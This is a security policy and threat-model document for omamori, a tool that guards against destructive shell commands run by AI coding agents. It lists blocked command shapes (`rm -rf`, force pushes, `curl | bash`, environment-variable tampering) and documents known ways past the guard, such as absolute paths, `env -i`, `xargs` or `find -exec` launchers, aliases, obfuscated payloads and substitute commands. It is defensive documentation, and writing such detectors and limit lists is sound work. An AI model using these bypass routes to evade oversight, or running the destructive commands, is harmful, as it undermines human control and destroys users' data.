# SECURITY

## How to read this document

This document covers omamori's security model, threat analysis, and known limitations. Different readers want different things:

| If you are... | Read in this order |
|---|---|
| **An operator** evaluating omamori for your team | [Security Model](#security-model) → [What It Protects](#what-it-protects-v090) → [Defense Boundary Matrix](#defense-boundary-matrix-v0101) → [Structural Limits](#structural-limits) → [Safe Defaults](#safe-defaults) |
| **A security researcher** auditing the design, or reporting a bypass | [Reporting a Vulnerability](#reporting-a-vulnerability) → [Design Invariants](#design-invariants-v090) → [Bypass Corpus Testing](#bypass-corpus-testing-v041) → [Audit Log](#audit-log-v070) → [Integrity Monitoring](#integrity-monitoring-v050) |
| **A contributor** preparing a PR | [AI-assisted Contribution Invariants](#ai-assisted-contribution-invariants-v093) |

For end-user installation and CLI usage, see [README.md](README.md). For known limitations classified by closure status — closed in v0.9.x / decided out of scope / structural — jump to [Bypass Corpus Testing → Known limitations (KNOWN_LIMIT)](#known-limitations-known_limit).

---

## Reporting a Vulnerability

Found a way to bypass a guarantee this document claims omamori provides, or a way to defeat its self-defense (disabling or uninstalling it without the guard blocking that action)? Report it privately rather than filing a public issue.

**Channel**: [GitHub Private Vulnerability Reporting](https://github.com/yottayoshida/omamori/security/advisories/new) (GitHub Security Advisories, enabled on this repository).

**Response time**: omamori is a single-maintainer project. Response is best-effort; there is no fixed SLA.

**In scope**: a bypass of a guarantee documented in the [Defense Boundary Matrix](#defense-boundary-matrix-v0101) or the README's [Verifiable Claims](README.md#verifiable-claims) table; a way to circumvent omamori's self-defense.

**Out of scope**: anything already documented as a known-limit ([Structural Limits](#structural-limits), [Bypass Corpus Testing → Known limitations](#known-limitations-known_limit)) or a structural limit inherent to the PATH-shim + static-analysis approach (see [How omamori works → Scope and Limitations](docs/how-it-works.md#scope-and-limitations)). These are welcome as regular GitHub issues, not private reports.

A report that leads to a fix follows the [Known-bypass-becomes-row rule](#known-bypass-becomes-row-rule): a new Defense Boundary Matrix row, a corpus test, and — if applicable — a new known-limit entry.

Please do not include exploit walkthroughs in public issues or PR descriptions; keep those in the private report.

> Verified against omamori **v0.13.1**. If a claim here disagrees with current repository state, trust the repository.

### Disclosure timeline

Pre-fix, a confirmed in-scope bypass stays private until a fix ships.

**Embargo upper bound**: 90 days from confirmation as an in-scope bypass. If 90 days pass with no fix, the reporter is free to disclose publicly.

The clock starts at confirmation, not at initial submission, so a low-quality or out-of-scope report does not start it. An interim acknowledgment or status update from the maintainer does not reset or extend the clock. This is the reporter's right to disclose, not a maintainer commitment to fix within 90 days; it does not change the best-effort, no-SLA posture stated above.

This right covers disclosing that the bypass exists, and how it was (or was not) mitigated — it is not an exception to this section's rule against exploit walkthroughs in public issues or PR descriptions: that rule applies regardless of embargo status, before and after the 90 days lapse.

A report can also be resolved by documenting the bypass as a structural limit (see [Known-bypass-becomes-row rule](#known-bypass-becomes-row-rule)) instead of shipping a fix. Documenting a limit is a valid resolution, not a stall — it starts the same post-fix disclosure path described below.

### Redaction policy

No discretionary redaction tier exists for omamori's own behavior. Once a bypass is resolved — by fix or by documenting it as a structural limit — it follows the [Known-bypass-becomes-row rule](#known-bypass-becomes-row-rule) in full: a Defense Boundary Matrix row, a corpus entry in `tests/hook_integration.rs`, and a known-limit entry where applicable. This is unchanged and remains full public.

**One narrow carve-out**: if a bypass is confirmed to chain through an unfixed third-party vulnerability (for example an unpatched OS or provider-sandbox flaw), the portion of the report that would disclose that third-party vulnerability is held until the third party ships a fix, or until the embargo above expires, whichever comes first. omamori's own mitigation, and the existence of the gap, are still disclosed on the normal timeline above — only the third-party exploit detail is withheld. Using this carve-out requires a known-limit entry recording the gap even while the detail is withheld, so the corpus stays honest about what it does not yet cover.

Payload and exploit-walkthrough detail is never published verbatim under this policy; the corpus test captures the class of the bypass, not attacker-ready reproduction steps.

### Corpus PR review criterion

A public pull request that adds a Defense Boundary Matrix row or a `tests/hook_integration.rs` corpus entry must not include exploit walkthroughs or step-by-step reproduction detail in its description, commit messages, or code comments — only the class of bypass and the fix. A reviewer may request changes to, or reject, a PR that violates this, citing this section.

---

## Security Model

`omamori` is a PATH-shim safeguard for AI-triggered shell commands. It reduces risk for a narrow set of destructive commands, but it is not a sandbox and it does not claim complete mediation.

## What It Protects (v0.9.0)

- recursive `rm` variants matched by the default rules
- `git reset --hard`
- force pushes (`--force`, `-f`, `--mirror`, a refspec that starts with `+`)
- `git clean`, except a dry run; one with a force option can still be blocked
- `chmod 777`, however it is written
- `find -delete` / `find --delete`
- `rsync --delete` and its variants (`--del`, every option that starts with `--delete-`, `--remove-source-files`, `--remove-sent-files`)
- Custom rules defined via `config.toml`

### Defense Boundary Matrix (v0.10.1+)

<!-- boundary-matrix:start -->

What is caught, what is not, and why. Status values: **supported** (tested on Tier 1 — see [CONTRACT.md → Supported tier](docs/CONTRACT.md#supported-tier) — expected to work on Tier 2, since the underlying detection mechanism is tool-agnostic) · **partial** (covered in some but not all tool paths) · **not covered** (no protection at this layer, but another layer may cover it) · **not applicable** (this layer's mechanism does not apply to this surface) · **out of scope** (deliberate design decision) · **structural limit** (cannot be addressed by static analysis).

A machine-readable projection of this matrix (surface list + per-layer status, one object per row) is published at [`docs/defense-boundary.json`](docs/defense-boundary.json) (schema: [`docs/defense-boundary.schema.json`](docs/defense-boundary.schema.json)), kept row-for-row in sync by the `invariants-check` CI job. This is step 4 of the [Known-bypass-becomes-row rule](#known-bypass-becomes-row-rule).

#### Caught

| Surface | Layer 1 (shim) | Layer 2 (hook) | Verified by |
|---------|----------------|----------------|-------------|
| Destructive recursive removal (`rm -rf`) | supported (let through as log-only when everything removed is a regenerable path or below the user's temporary directory) | supported | `omamori test`, CI, hook integration |
| `git reset --hard` | supported | supported | `omamori test`, CI, hook integration |
| `git push --force` / `git clean -f` | supported | supported | `omamori test`, CI, hook integration |
| `chmod 777` | supported | supported | `omamori test`, CI, hook integration |
| `find -delete` / `rsync --delete` variants | supported | supported | `omamori test`, CI, hook integration |
| The commands above in another spelling: an option cut short or bundled, `rm -R`, a `+` refspec, `chmod a+rwx` | supported | supported | Hook integration, `built_in_rules_stop_what_they_name_however_the_program_lets_it_be_written` |
| Full-path execution (`/bin/rm -rf`) | not covered | supported | Hook integration Phase 2 rule tests |
| Shell wrapper evasion (`sudo env bash -c "rm -rf"`, wrapper options and their values included) | not covered | supported | Hook integration unwrap tests |
| Pipe-to-shell (`curl URL \| bash` and wrapper variants) | not covered | supported | Hook integration pipe-to-shell corpus |
| Dynamic command generation (`bash -c "$(cmd)"`) | not covered | supported (fail-close) | Hook integration |
| PATH override bypass (`PATH=/usr/bin:$PATH rm`) | not covered | supported (v0.10.1) | Hook integration, acceptance test T-3' |
| Env-var tampering (`unset CLAUDECODE`, `export -n`) | not covered | supported | Hook integration env-tampering corpus |
| Self-disablement (`config disable`, `uninstall`) | supported (env guard) | supported (Phase 2 builtin rules) | Acceptance tests |
| Config/hook file editing (Edit/Write operations) | not applicable | supported (Claude Code only — Codex CLI's hook sees shell commands alone; v0.9.7–1.3.0 the Claude Code entry routed `Bash` only and this never ran, [#576](https://github.com/yottayoshida/omamori/issues/576)) | Hook integration file-protection tests, `tool_calls_through_the_installed_hook`, ACCEPTANCE_TEST.md live row |
| Audit secret read from a shell command (a word that names the secret or its directory, under What Names the Audit Secret) | not applicable | supported (every provider whose shell commands reach the hook; commands that only read names are exempt) | Hook integration `shell-secret-*` cases, `a_shell_command_that_names_the_audit_secret_is_blocked` |
| Config/hook file editing from a shell command (the write positions under What a Shell Write Is) | not applicable | supported (every provider whose shell commands reach the hook; forms not listed there are not reached, [#577](https://github.com/yottayoshida/omamori/issues/577)) | Hook integration `shell-write-*` cases, `a_shell_command_that_writes_a_protected_file_is_blocked` |
| Static shell expansion obfuscation (`$'rm'`, `$"rm"`, `${IFS}rm`, `{rm,-rf,/}`, `r$'m'`) | not covered | supported (v0.10.2) | Hook integration `obfuscated-*`, unit tests |
| Self-modification commands in command context (`omamori config disable/enable/add`, `uninstall`, `init --force`, `override`, `doctor --fix`, `explain`, `break-glass`, `audit key rotate`) | supported (env guard) | supported (Phase 2 builtin rules `omamori-*-block`, v0.10.3+ DI-13) | `tests/config::omamori_self_protect_rules_match_via_phase2`, acceptance tests |

"Supported" in the rows above holds for the command as written in the shapes the tests cover. There are shapes in which neither layer sees the command — a destructive command called by absolute path, or `env -i` before a self-modification command, combined with a launcher the hook does not look inside: see [Rules That Never See the `omamori` Command](#rules-that-never-see-the-omamori-command-586) ([#586](https://github.com/yottayoshida/omamori/issues/586), [#593](https://github.com/yottayoshida/omamori/issues/593)).

#### Not caught — by design

| Surface | Reason | Reference |
|---------|--------|-----------|
| Interpreter commands (`python -c "shutil.rmtree(...)"`) | Zero real-world incidents in target tools; protocol-level enforcement (MCP) is the right layer | [#74](https://github.com/yottayoshida/omamori/issues/74) |
| Commands outside the curated rule set | omamori guards a narrow set of known destructive patterns, not arbitrary commands | [Security Model](#security-model) |
| `git push --force-with-lease` | The remote refuses it when the branch has moved since the last fetch | [How omamori works](docs/how-it-works.md#what-it-blocks) |
| A force push that `git` takes from an alias or from its configuration, `-c` included, or that plumbing makes (`git send-pack`) | The configuration also comes from files and variables that are not on the command line; a rule reads the options and refspecs of `git push` | [How omamori works](docs/how-it-works.md#what-it-blocks) |
| AI overwrites/destroys user source files via native Write/Edit tools | Command-guard scope: omamori's hook sees every Claude Code tool call but judges an editor-tool write only against omamori's own files; a write to anything else is left to the agent's own permission flow | Git hygiene (`git diff` before commit), AI tool file sandbox |

#### Not caught — structural limit

| Surface | Why | Mitigation |
|---------|-----|------------|
| Obfuscated commands (base64, hex, runtime variable indirection `X=rm; $X -rf`) | Static analysis cannot decode runtime-constructed commands. Note: *static* expansion (`$'rm'`, `${IFS}rm`, brace expansion) IS caught since v0.10.2; this row covers runtime-evaluated forms only | Sandbox isolation |
| Mid-word brace expansion at verb position (`r{m,}`) | `{` in mid-word is FP-prone (`file{.bak}`); prefix-only brace detection | Sandbox isolation |
| `bash -c "$VAR"` (variable set earlier in shell) | Requires runtime evaluation | Sandbox isolation |
| `alias rm='/bin/rm'` | Alias overrides bypass string matching | Layer 2 hooks cover AI tool paths |
| Heredoc / encoded payloads decoded at execution time | Static analysis boundary | Sandbox isolation |
| `source /dev/fd/N N<&0` (standalone fd-dup stdin alias) | Standalone: requires parsing `N<&0`-style redirections and fd equivalence tracking. However, when used after a pipe (e.g. `curl … \| bash -c 'source /dev/fd/3' 3<&0`), pipe-to-shell detection catches the `bash` launcher on the pipe RHS regardless of inner fd-dup content | Sandbox isolation (standalone); pipe-to-shell catches piped variant |

For per-tool hook coverage (Claude Code vs Codex CLI vs Cursor), see [Hook Coverage (Layer 2)](#hook-coverage-layer-2). For the full closure history, see [Known limitations (KNOWN_LIMIT)](#known-limitations-known_limit).

<!-- boundary-matrix:end -->

### Known-bypass-becomes-row rule

When a new bypass surfaces, the response is not just a code fix. It is also:

1. A row added to the Defense Boundary Matrix above.
2. A corpus entry added to `tests/hook_integration.rs`.
3. An entry in the [Known limitations](#known-limitations-known_limit) section (if closed) or Structural limits table (if not closable).
4. A mirrored entry in [`docs/defense-boundary.json`](docs/defense-boundary.json) (enforced by the `invariants-check` CI job).

This rule ensures that the boundary matrix and test corpus grow together and that bypass discovery is treated as a documentation event, not just a code event.

### v0.2.0 Security Changes

- **`enabled: false` and config.toml editing risk**: The `enabled` flag allows users to intentionally disable individual rules. This opens a new attack vector: an AI agent could attempt to edit `config.toml` to disable protection rules. Mitigations:
  - Config file requires `chmod 600` permissions (enforced at load time)
  - Violation of blocked destination paths **disables the rule** (enforcement, not just warning)
  - Users should not allow AI tools to edit `~/.config/omamori/config.toml`

- **`move-to` destination validation**: The `move-to` action validates destinations at two points:
  - **Config load time**: Absolute path required, blocked system prefixes checked via `canonicalize()`, symlinks rejected
  - **Runtime**: Directory existence, `is_dir()`, symlink re-check via `symlink_metadata()`, blocked prefixes re-checked via `canonicalize()` (catches paths created after config load)

- **Blocked destination prefixes**: `/usr`, `/etc`, `/System`, `/Library`, `/bin`, `/sbin`, `/var`, `/private`. Rules with blocked destinations are automatically disabled.

- **Basename collision avoidance**: When `move-to` processes multiple targets, a dedup suffix (`_2`, `_3`, ...) prevents same-named files from overwriting each other. Which names are the same is asked of the destination volume, not decided by comparing spellings: `foo` and `Foo` are one name on a default macOS volume, and so are the two Unicode forms of `é` ([#611](https://github.com/yottayoshida/omamori/issues/611)).

- **Cross-device move rejection**: `move-to` uses `rename(2)` which is atomic on the same filesystem. Cross-device moves (`EXDEV`) are rejected to avoid the TOCTOU window that copy+delete would introduce.

- **Staging subdirectory hardening against symlink planting (v0.13.x, #410)**: `move-to` quarantines targets into a timestamped subdirectory under the (already validated) destination. Prior to this hardening, that subdirectory was created non-exclusively (`create_dir_all`), so a symlink pre-planted at the predictable `<destination>/<unix-secs>` path would be followed, redirecting the quarantine `rename` to an attacker-controlled location. The subdirectory is now created exclusively (`create_dir`, which never follows a symlink at the target path and fails on any pre-existing entry) with a high-entropy random suffix; on a name collision the create is retried with a fresh random suffix (bounded, then fails closed) rather than a predictable sequential one, so an attacker cannot pre-occupy the whole candidate space. **Residual risk**: this closes pre-planted-symlink attacks only. A same-user active watcher process could still race between the exclusive create and the subsequent `rename` calls into it (delete-then-replant at the now-known real path); full closure would require fd-relative operations (`openat`/`renameat`), deferred as future hardening. Such a process could also create an entry inside the subdirectory between the check that a name is free and the `rename` to it, and that entry could be replaced; a target already moved there is not, since one call moves its targets one at a time. This residual requires a local process with write access to the destination — at minimum the invoking user, who already has legitimate write access to wherever `move-to` is configured to point, watching the destination path closely enough to win that race window. World-writable, non-`sticky` destinations extend that requirement to any local user, not just the invoking one.

## Design Invariants (v0.9.0+)

| ID | Invariant | Enforcement |
|----|-----------|-------------|
| DI-7 | `doctor --fix` is blocked in AI environments | `guard_ai_config_modification("doctor --fix")` — prevents baseline normalization to hide tampering |
| DI-8 | `explain` is blocked in AI environments | `guard_ai_config_modification("explain")` — prevents oracle attacks (probing which commands are blocked) |
| DI-9 | *(Retired in v0.10.4)* | Was: `doctor --fix` and `explain` in `blocked_string_patterns` (meta-pattern defense-in-depth). Protection now provided by Phase 2 builtin rules `omamori-doctor-fix-block` and `omamori-explain-block` (DI-13) |
| DI-10 | `doctor --fix` repair order: install → hooks → chmod → baseline (last) | Baseline must reflect the post-repair state, not the pre-repair state |
| DI-11 | Command separators `\n`, `\r`, `&` are normalized before tokenization | `normalize_compound_operators` treats unquoted newlines as `;` and space-separates `&` (excluding `&>`, `>&`, `2>&1`, `<&` redirects; a `|` after an unescaped `>` or `>&` is part of a redirect, not a pipe) |
| DI-12 | Env var tampering detection is token-level, not string-level | Phase 1B `detect_env_var_tampering` uses `shell_words::split` after normalization, and starts from the command and the wrappers that `prefixes()` finds, to prevent false positives on quoted strings and arguments |
| DI-13 | Phase 2 builtin rules cover self-modification verbs (v0.10.3+, updated v0.10.4, updated for `config add` in v0.12.5, updated for `audit key rotate` in v0.13.x) | Eight `omamori-*-block` builtin rules in `default_rules()` block self-modification commands (`config disable/enable/add`, `uninstall`, `init --force`, `override`, `doctor --fix`, `explain`, `break-glass`, `audit key rotate`) via Phase 2 token-level rule matching. Each rule uses the `subcommand` field so `args[0]` must match exactly, preventing false positives like `omamori exec -- echo disable config`. Prior to v0.10.4 these served as defense-in-depth alongside Phase 1A meta-patterns; since v0.10.4 they are the primary Layer 2 defense for self-modification verbs. Enforced by unit tests `default_rules_includes_omamori_self_protect_eight_rules` + `omamori_self_protect_rules_skip_false_positive_data_args`. |
| DI-14 | *(Retired in v0.10.4)* | Was: data-context recognition via `strip_quoted_data` (v0.10.3). Removed with meta-pattern infrastructure — Phase 2 builtin rules use token-level matching that inherently distinguishes command context from data arguments via the `subcommand` field. |
| DI-15 | *(Retired in v0.10.4)* | Was: data-context substitution preservation via `subst_depth` tracking (v0.10.3). Removed with `strip_quoted_data` — no longer needed since meta-pattern substring matching is gone. |
| DI-16 | *(Retired in v0.10.4)* | Was: data-flag allow emits audit with `layer2:relaxed:*` tag (v0.10.3). Removed with the data-context heuristic — `relaxed_by` field is always `None`. |

### `hook-check --json-error` schema (v0.10.3+, extended in #249)

When `--json-error` is passed to `omamori hook-check`, **all deny paths** emit a single JSON object to **stderr** (in place of free-form text). Allow paths still emit the regular Claude Code hook response on stdout. AI agent integrations consume this for retry / approach-switch decisions.

**Scope**: the JSON contract applies to all deny paths — shell-command blocks (Phase 1B token detection / Phase 2 rule match / Phase 2 structural unwrap), malformed hook input, and file-op deny on protected paths. AI agents parse one format regardless of block reason.

**Schema**:

```json
{
  "blocked": true,
  "layer": "layer2:meta-pattern" | "layer2:rule" | "layer2:structural" | "layer2:pipe-to-shell:<wrapper>" | "layer2:obfuscated-expansion" | "layer2:input-validation" | "layer2:file-protection",
  "rule_id": "<rule_name or layer-specific identifier>",
  "reason": "<human-readable message>",
  "matched_pattern": "<pattern string>" | null,
  "matched_position": { "start": <usize>, "end": <usize> } | null,
  "hint": "<action guidance for AI agent>",
  "warnings": ["<operator warning>", "..."]
}
```

**Field semantics**:

- `blocked`: always `true` (allow path uses Claude Code hook response, not this schema)
- `layer`: forensic layer identifier prefixed with `layer2:` to match the audit log `detection_layer` field exactly. Stderr JSON `layer` and audit row `detection_layer` are interchangeable for correlation
- `rule_id`: for `BlockRule` it is the rule name (e.g. `omamori-config-modify-block`); for `BlockMeta` it is the reason string itself; for `BlockStructural` it is the constant string `"structural"`; for input validation it is `"invalid-input"`; for file protection it is `"protected-file"` when a `PROTECTED_FILE_PATTERNS` entry actually matched or the path is inside the location `~/.local/share/omamori` resolves to (#486 — then `matched_pattern` is `.local/share/omamori`, which the path itself need not contain), or `"unresolvable-base"` (#175) when a *relative* `file_path` couldn't be evaluated at all because the process's working directory was unresolvable — see the `layer2:file-protection` row below
- `matched_pattern`: the protected pattern token when known. `null` for structural blocks, Phase 1B token-level detections, input validation errors, and the `"unresolvable-base"` fail-close case above (no pattern was ever evaluated, so none is reported)
- `matched_position`: byte range `[start, end)` of the match in the original command string when known; `null` when position tracking is not available for the layer
- `warnings` (optional, #494): the lines text mode would have printed while handling the block, in the same order — operator warnings from the audit layer (a key store it cannot use, an append that failed, a high-water-mark it could not advance), from the detector configuration (an invalid detector entry in `config.toml`), from the structural policy routing (a config that failed to load or is degraded, a staging write that failed under `[audit] strict = true`), from a break-glass bypass that could not be audited, and the notes that come with them (the audit log's periodic prune, `omamori: pruned N audit entries …`; the staging prune's count). Human text that may name paths, for display rather than parsing; the same lines reach the same session through stderr in text mode. Absent when there is nothing to report — with a healthy store and configuration that is every run except the one whose append triggers the audit log's periodic prune — so output that parsed before still parses the same
- `hint`: action guidance for the AI agent consumer. Every hint that names an omamori command uses a "Tell the user:" pattern: the agent is to pass it on rather than run it, because the command is refused to an agent. Shell-command blocks tell the user they can run `omamori explain -- <command>` in their own terminal. Each word that is not plain letters, digits and `_ . / : @ + - ,` is single-quoted, so under a default bash or zsh the pasted line runs `explain` alone (a user's own zsh global alias on a plain word is outside this). The command is not embedded — the hint says `omamori explain -- <the command>` — when quoting would make `explain` read it differently from the hook (a `$'…'` word, for one), when it holds a backtick, or when it holds non-ASCII characters, which the hook's parser does not carry through intact ([#586](https://github.com/yottayoshida/omamori/issues/586)). The text-mode hint for a block by a built-in rule also names `omamori break-glass --rule <rule>`, except for the `omamori-*-block` rules, which break-glass cannot lift; a block because an active bypass could not be audited under `[audit] strict = true` says so instead. For a rule of the user's own, which break-glass does not take, it names `omamori config disable <rule>`. Input validation and file protection blocks direct the AI to inform the user and offer alternatives — the `"unresolvable-base"` case's hint explicitly says the file's protection status was never determined, not that it matched a protected pattern

**Layer values**:

| Layer | Deny path |
|-------|-----------|
| `layer2:meta-pattern` | Phase 1B token-level detection (env tampering, config commands) |
| `layer2:rule` | Phase 2 rule match (e.g. `rm-recursive-to-trash`), including a rule under an active break-glass bypass that could not be audited while `[audit] strict = true` |
| `layer2:structural` | Phase 2 structural detection (no wrapper kind) |
| `layer2:pipe-to-shell:<wrapper>` | Phase 2 pipe-to-shell with wrapper (e.g. `env`, `bash`) |
| `layer2:obfuscated-expansion` | Phase 2 obfuscated expansion detection |
| `layer2:input-validation` | Malformed or incomplete hook input (JSON parse failure or missing fields) |
| `layer2:file-protection` | Protected file modification attempt (`rule_id: "protected-file"`), including a write under the location a symlinked data directory resolves to, or a relative path that couldn't be evaluated because the working directory was unresolvable (`rule_id: "unresolvable-base"`, #175 — fail-closed, not necessarily a real match) |

**Security note — input validation errors**: `MalformedJson` and `MalformedMissingField` emit identical JSON (same layer, rule_id, reason) to minimize oracle exposure. Attackers cannot distinguish JSON parse failures from missing-field errors, preventing incremental input refinement. The reason string is static and never includes raw stdin content to prevent reflection attacks.

**Audit rows in `--json-error` mode** (#494):

A shell command blocked with `--json-error` is recorded in the audit chain exactly as in text mode — `layer2:meta-pattern`, `layer2:rule` and the structural layers. (A break-glass bypass blocked because its own audit failed under `[audit] strict = true` is recorded in neither mode: that failure is why it blocks.) The audit layer hands its warnings back to the hook instead of printing them ([ADR-0013](docs/adr/0013-audit-warnings-are-returned-and-the-caller-prints-them.md)), and they travel in the object's `warnings` field, so stderr stays one parseable JSON object even in degraded audit environments (missing or unreadable audit secret, full disk, broken permissions). Until #494 this mode skipped the audit row to keep that guarantee, so `omamori audit show --action block` missed its events. Deny paths that text mode does not audit either — malformed hook input, protected file operations — are unchanged.

**Stability**: `blocked`, `layer`, `rule_id`, `reason`, `hint` are stable contract fields. Additional fields may be added in minor releases. AI agents should ignore unknown keys.

`guard_ai_config_modification` call sites: 9 (as of v0.9.0).

## Integrity Monitoring (v0.5.0+)

omamori verifies that its own defense layers are intact. This addresses the question: "who guards the guard?"

### Two-Tier Check

| Tier | When | What | Cost | Catches |
|------|------|------|------|---------|
| **Canary** | Every shim invocation | `.integrity.json` exists + own symlink target = omamori binary | ~0.05ms (stat + readlink) | Shim deletion/replacement |
| **Full check** (`omamori status`) | On-demand | All shims, hook content hash, config perms + hash, core policy, PATH order | ~5-10ms | All tampering including subtle hook edits |

### `.integrity.json` Baseline

- **Location**: `~/.omamori/.integrity.json`
- **Protection**: chmod 600, `O_NOFOLLOW`, atomic write (temp → fsync → rename), hook block list
- **Contents**: SHA-256 hashes of hooks and config, shim symlink targets, version, timestamp
- **Trusted transitions**: Auto-updates only from omamori-initiated operations (install, hook regen, config CLI). External edits produce WARN on next check, not auto-update

### Hook Content Hash (T2 fix, DREAD 9.0)

`ensure_hooks_current()` compares the SHA-256 of `render_hook_script()` (implementation-derived expected content) against the actual file on disk. This detects attacks where the version comment is preserved but the hook body is rewritten (e.g. `exit 2` → `exit 0`).

Using implementation-derived content as source of truth (not stored baseline) eliminates baseline tampering as an attack vector for hook verification.

### Hook Exec Path Contract Verification (#349, liveness only — accepted limitation)

Before persisting a resolved exec path into a hook script (`regenerate_hooks()`'s background self-repair, `install --hooks`), omamori spawns that path directly and confirms it actually satisfies the `hook-check --provider <provider>` CLI contract with a known-benign payload, in an environment isolated from the real user's `HOME`/`XDG_CONFIG_HOME` (so the probe's outcome doesn't depend on the user's own rules). This closes the class of bug where a stale/incompatible binary (e.g. a `cargo build` dev artifact resolved mid-session) gets silently baked into a hook, causing every subsequent Bash call to fail-close.

**This is a liveness check, not an authenticity check.** It confirms the resolved binary runs and responds to the expected CLI surface — it does not confirm the binary is the genuine, unmodified omamori release. A binary crafted to always return an ALLOW decision regardless of input would pass this verification unchanged. Detecting that class of tampering requires provenance/signature verification of the resolved binary, which is a separate, not-yet-implemented layer (tracked in #354). The exec-path resolution itself is also still subject to the TOCTOU window described below — verification narrows it but cannot close it, since the resolved path could in principle be swapped between the probe and the subsequent write (this requires write access to the resolved binary's path, which already implies the attacker controls what omamori itself would execute — a root-of-trust compromise, not a new privilege).

### TOCTOU Risk (accepted)

Canary checks point-in-time state. Tampering between checks is not detected until the next shim invocation. This is a structural limitation of the no-daemon design. A filesystem watcher or daemon would eliminate this gap but contradicts omamori's zero-daemon philosophy.

### Self-Defense for Baseline

| Attack | Protection |
|--------|-----------|
| AI edits `.integrity.json` (Claude Code Edit/Write) | Hook block pattern: `".integrity.json"` |
| AI edits `.integrity.json` (Cursor Bash) | `PROTECTED_FILE_PATTERNS` match |
| AI deletes `.integrity.json` | Canary detects missing file; auto-regenerates on next shim invocation |
| AI tampers baseline to match tampered state | Implementation-derived hook hash ignores baseline for hook verification |

## Core Policy Immutability (v0.5.0+)

The built-in rules are structurally enforced in the binary. Config.toml cannot disable or weaken them. Two groups carry the `is_builtin` flag and both are covered here: the destructive-command rules listed under [What It Protects](#what-it-protects-v090), and the `omamori-*-block` self-protection rules described under [Hook Coverage](#recursive-unwrap-stack-v060). The second group arrived later (DI-13, v0.10.3+) than this section did.

### Immutability Scope

| Field | User can override? | Rationale |
|-------|-------------------|-----------|
| `enabled` | **No** | Core purpose of immutability |
| `action` | **Only to `block`** | `log-only` = effective disable. `trash`, `move-to` and `stash-then-exec` each protect against some commands and not others, so none of them is an upgrade of another ([#612](https://github.com/yottayoshida/omamori/issues/612)) |
| `command`, `subcommand` | **No** | Changed command = rule never matches |
| `match_all` / `match_any` | **No** | Empty arrays = unexpected match behavior |
| `destination` | **No** | Tied to action semantics |
| `message` | **Yes** | Localization / customization. No security impact |

A rule of the user's own cannot weaken one either: where both match a command, the user's applies only if its action is `block`.

### Override Mechanism

For legitimate use cases (CI environments, solo developers), `omamori override disable <rule>`:
- Writes to `[overrides]` section in config.toml
- Blocked by `guard_ai_config_modification()` in AI context
- Blocked by the Phase 2 builtin rule `omamori-override-block` (DI-13) — except in the shapes under [Rules That Never See the `omamori` Command](#rules-that-never-see-the-omamori-command-586)
- Restores with `omamori override enable <rule>`

### Design Decision: Structural > Detection

Core immutability uses structural enforcement (binary ignores config overrides for core rules) rather than detection-based approaches (HMAC signing of config). "Tampering is meaningless" is stronger than "tampering is detected."

### The Verb Position Is Not Pinned (#395)

A separate axis from immutability: this is about which commands the self-protection rules
*match*, not about whether they can be turned off.

Each `omamori-*-block` rule declares a subcommand, and DI-13 requires the first argument to
equal it — that is what stops `omamori exec -- echo disable config` from matching a rule
whose `match_any` contains `disable`. The gate constrains that first position and nothing
after it. `match_any` is then tested against every argument, so a protected verb is matched
wherever it appears rather than at the verb position specifically: for the rule guarding
config mutation, `omamori config <anything> add` matches on the same grounds that
`omamori config add` does.

That is reachable with real subcommands: `omamori config list add` (`list` ignores extra
arguments) and `omamori config validate add` (`validate` takes a path, which can be named
`add`) are both blocked. `match_all` has the same property: the rule guarding `audit key
rotate` requires both `key` and `rotate` among the arguments in any order, so `omamori audit
show --rule key --action rotate` — a read-only command carrying both words as flag *values*
— matches it and is blocked (#387). That case is pinned by a test as accepted current
behaviour rather than left as a comment.

Within this axis the failure mode is an **over-block**, never a bypass — a legitimate command
refused, not a destructive one allowed. (The first-position gate itself can be sidestepped:
the hook does not split a command the way the shell does, so a redirect placed before the
subcommand moves it out of the first position — see the next section.) What makes this worth
stating is that nothing in a rule's own definition says the match is position-independent,
so a collision looks arbitrary from the outside: a subcommand added later that happens to
take one of these words as an argument would be blocked for a reason the rule does not
explain.

**Decided not to close it** (2026-10-11): every reachable collision is a command nobody needs
to run that way, and closing it means giving rules a way to say "this verb belongs at
argument N" — a change to the matching every rule goes through, where a mistake would turn
some other rule's block into an allow (the direction the breaking-change policy freezes) to
narrow over-blocks nobody hits. A new subcommand that takes one of these words as an argument
is the reason to reopen it.

### Rules That Never See the `omamori` Command (#586)

The self-protection rules are what stands between an AI agent and `omamori override disable
…` once `env -i` has removed the detector variables the CLI's own guard reads. These shapes
keep the hook from matching any rule against the `omamori` invocation:

- a launcher the hook does not look inside — `xargs`, `parallel`, `find -exec`, `env -S '…'`
  outside a pipe, a `$(…)` or backtick inside an argument, `tcsh -c` and `su -c`
  ([#593](https://github.com/yottayoshida/omamori/issues/593)); and interpreters such as
  `perl -e`, out of scope since [#74](https://github.com/yottayoshida/omamori/issues/74).
  These are allowed at Layer 2 on the assumption that the CLI's own guard still stops the
  inner `omamori` command, which `env -i` defeats. The list is what has been measured, not a
  bound: anything the hook passes without opening it has the same property.

The destructive-command rules are no better off on these shapes when the command is called
by absolute path (`xargs /bin/rm -rf …`): the PATH shim only sees a command called by name
through `PATH` with the detector variables present, so neither layer stops it. G-1 lists this
as a known gap, as G-5 does the self-protection side.

## Structural Limits

- Full-path execution such as `/bin/rm` or `/usr/bin/git` can bypass the PATH shim. Mitigated by Layer 2 hooks (Claude Code + Cursor) — except in the shapes under [Rules That Never See the `omamori` Command](#rules-that-never-see-the-omamori-command-586).
- `find -exec /bin/rm {} \;` bypasses both the find shim and the rm shim because rm is invoked via absolute path, and the hook does not look inside `find -exec` either ([#593](https://github.com/yottayoshida/omamori/issues/593)).
- `sudo` may change PATH before the shim runs.
- Interpreter commands (`python -c "shutil.rmtree(...)"`) are not detected by the unwrap stack (which handles bash/sh/zsh/dash/ksh only). [Decided out of scope per #74](https://github.com/yottayoshida/omamori/issues/74): zero real-world incidents in target tools (Claude Code, Cursor, Codex CLI).
- **Dynamic command generation** (`bash -c "$(cmd)"`, backtick substitution) inside shell launchers is **blocked** (fail-close) because the inner content cannot be statically analyzed.
- **Obfuscated commands** (base64 encoding, heredoc, variable indirection, string concatenation outside shell launchers) **cannot be detected**. This is a fundamental limitation of static analysis.
- **Bypass-by-substitution**: AI agents may attempt alternative commands (e.g., `rmdir`, `unlink`, `python os.rmdir()`) when their primary method is blocked. The unwrap stack partially mitigates this for shell launcher wrapping, but cannot prevent all substitution patterns. Protocol-level enforcement (#14 MCP) is the structural answer.
- Commands outside the curated default rules are not protected.
- Non-existent `destination` paths skip `canonicalize()` validation at config load time (caught at runtime via fail-close).
